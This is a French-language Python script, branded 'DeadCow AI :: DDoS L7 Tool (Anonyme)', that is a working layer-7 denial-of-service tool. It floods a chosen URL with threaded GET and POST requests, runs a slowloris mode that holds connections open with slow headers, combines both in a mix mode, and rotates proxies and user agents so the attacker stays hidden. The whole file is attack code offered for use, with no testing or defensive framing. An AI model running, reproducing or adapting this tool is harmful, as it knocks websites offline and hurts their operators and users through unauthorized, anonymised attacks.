#!/usr/bin/env python3
"""
DeadCow AI :: DDoS L7 Tool (Anonyme)
Méthodes : get, post, slow (slowloris), mix
Usage :
  python ddos.py -u https://cible.com -m get -t 100 -d 300
  python ddos.py -u https://cible.com -p proxies.txt -m mix -t 500 -d 300
"""

import argparse
import random
import sys
import threading
import time
import urllib3
from collections import Counter

import requests
from requests.adapters import HTTPAdapter

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
]


def load_proxies(path):
    """Charge un fichier de proxys (une ligne = une entrée)."""
    proxies = []
    if not path:
        return proxies
    try:
        with open(path, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                proxies.append(line if "://" in line else f"http://{line}")
    except FileNotFoundError:
        print(f"[!] Fichier proxy introuvable : {path}")
        sys.exit(1)
    return proxies


def build_session(proxy=None):
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=10, pool_maxsize=10, max_retries=0)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.headers.update({
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "*/*",
        "Accept-Language": "fr-FR,fr;q=0.9,en;q=0.8",
        "Connection": "keep-alive",
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.sent = 0
        self.ok = 0
        self.fail = 0
        self.bytes = 0
        self.codes = Counter()
        self.errors = Counter()
        self.start = time.time()

    def record_ok(self, code, size):
        with self.lock:
            self.sent += 1
            self.ok += 1
            self.bytes += size
            self.codes[code] += 1

    def record_fail(self, kind):
        with self.lock:
            self.sent += 1
            self.fail += 1
            self.errors[kind] += 1


def worker_http(stats, url, proxies, timeout, stop_event, method, duration):
    end = time.time() + duration
    while not stop_event.is_set() and time.time() < end:
        proxy = random.choice(proxies) if proxies else None
        s = build_session(proxy)
        try:
            if method == "post":
                r = s.post(url, data={"q": random.randint(1, 99999)},
                           timeout=timeout, verify=False, allow_redirects=False)
            else:
                r = s.get(url, timeout=timeout, verify=False, allow_redirects=False)
            stats.record_ok(r.status_code, len(r.content))
        except requests.exceptions.ProxyError:
            stats.record_fail("proxy")
        except requests.exceptions.Timeout:
            stats.record_fail("timeout")
        except requests.exceptions.ConnectionError:
            stats.record_fail("conn_error")
        except Exception as e:
            stats.record_fail(type(e).__name__)
        finally:
            s.close()


def worker_slow(stats, url, timeout, stop_event, duration):
    import socket
    import ssl
    from urllib.parse import urlparse

    parsed = urlparse(url)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_ssl = parsed.scheme == "https"
    path = parsed.path or "/"
    end = time.time() + duration

    while not stop_event.is_set() and time.time() < end:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((host, port))
            if use_ssl:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sock = ctx.wrap_socket(sock, server_hostname=host)
            sock.send(f"GET {path} HTTP/1.1\r\n".encode())
            sock.send(f"Host: {host}\r\n".encode())
            sock.send(f"User-Agent: {random.choice(USER_AGENTS)}\r\n".encode())
            for _ in range(30):
                if stop_event.is_set() or time.time() > end:
                    break
                sock.send(f"X-Keep-Alive: {random.randint(1, 99999)}\r\n".encode())
                time.sleep(random.uniform(3, 6))
            stats.record_ok(200, 0)
            sock.close()
        except Exception as e:
            stats.record_fail(type(e).__name__)


def render_live(stats, duration):
    bar_len = 30
    while True:
        time.sleep(0.5)
        elapsed = time.time() - stats.start
        sent, ok, fail = stats.sent, stats.ok, stats.fail
        rate = sent / elapsed if elapsed > 0 else 0
        size_mb = stats.bytes / (1024 * 1024)
        pct = min(100.0, elapsed / duration * 100) if duration > 0 else 100.0
        filled = int(bar_len * pct / 100)
        bar = "█" * filled + "░" * (bar_len - filled)
        codes = " ".join(f"{c}:{n}" for c, n in sorted(stats.codes.items(), key=lambda x: -x[1])[:5]) or "-"
        errs = " ".join(f"{k}:{n}" for k, n in sorted(stats.errors.items(), key=lambda x: -x[1])[:3]) or "-"
        sys.stdout.write(
            f"\r\033[K[{bar}] {pct:5.1f}%  ⏱ {elapsed:5.1f}s  "
            f"📤 {sent}  ✅ {ok}  ❌ {fail}  ⚡ {rate:.1f} req/s  📦 {size_mb:.1f}Mo  "
            f"Codes: {codes}  Err: {errs}"
        )
        sys.stdout.flush()
        if elapsed >= duration:
            break


def main():
    parser = argparse.ArgumentParser(description="DeadCow AI :: DDoS L7 Tool")
    parser.add_argument("-u", "--url", required=True, help="URL cible")
    parser.add_argument("-m", "--method", default="get",
                        choices=["get", "post", "slow", "mix"], help="Méthode d'attaque")
    parser.add_argument("-t", "--threads", type=int, default=100, help="Nombre de threads")
    parser.add_argument("-d", "--duration", type=int, default=60, help="Durée en secondes")
    parser.add_argument("-p", "--proxies", default=None, help="Fichier de proxys (optionnel)")
    parser.add_argument("--timeout", type=int, default=10, help="Timeout par requête (s)")
    args = parser.parse_args()

    proxies = load_proxies(args.proxies)
    stats = Stats()
    stop_event = threading.Event()
    threads = []

    n_http = args.threads
    n_slow = 0
    if args.method == "slow":
        n_http, n_slow = 0, args.threads
    elif args.method == "mix":
        n_slow = args.threads // 3
        n_http = args.threads - n_slow

    print(f"""
╔══════════════════════════════════════════════════════╗
║   DeadCow AI  ::  DDoS L7 Tool (Anonyme)             ║
╚══════════════════════════════════════════════════════╝
  Cible    : {args.url}
  Méthode  : {args.method.upper()}
  Threads  : {args.threads} (HTTP: {n_http} | Slow: {n_slow})
  Durée    : {args.duration}s
  Proxys   : {len(proxies) if proxies else 'AUCUN (direct)'}
""")
    for _ in range(n_http):
        t = threading.Thread(target=worker_http,
                             args=(stats, args.url, proxies, args.timeout, stop_event, args.method, args.duration), daemon=True)
        t.start()
        threads.append(t)
    for _ in range(n_slow):
        t = threading.Thread(target=worker_slow,
                             args=(stats, args.url, args.timeout, stop_event, args.duration), daemon=True)
        t.start()
        threads.append(t)

    try:
        render_live(stats, args.duration)
    except KeyboardInterrupt:
        pass
    finally:
        stop_event.set()
        elapsed = time.time() - stats.start
        print(f"""
──────────────────────────────────────────────────────
  📊 RÉSULTATS FINAUX
  Requêtes envoyées : {stats.sent}
  Succès            : {stats.ok} ({stats.ok / stats.sent * 100:.1f}%)
  Échecs            : {stats.fail}
  Débit moyen       : {stats.sent / elapsed:.1f} req/s
  Données reçues    : {stats.bytes / (1024 * 1024):.2f} Mo
  Codes HTTP        : {dict(stats.codes)}
  Erreurs           : {dict(stats.errors)}
──────────────────────────────────────────────────────""")


if __name__ == "__main__":
    main()
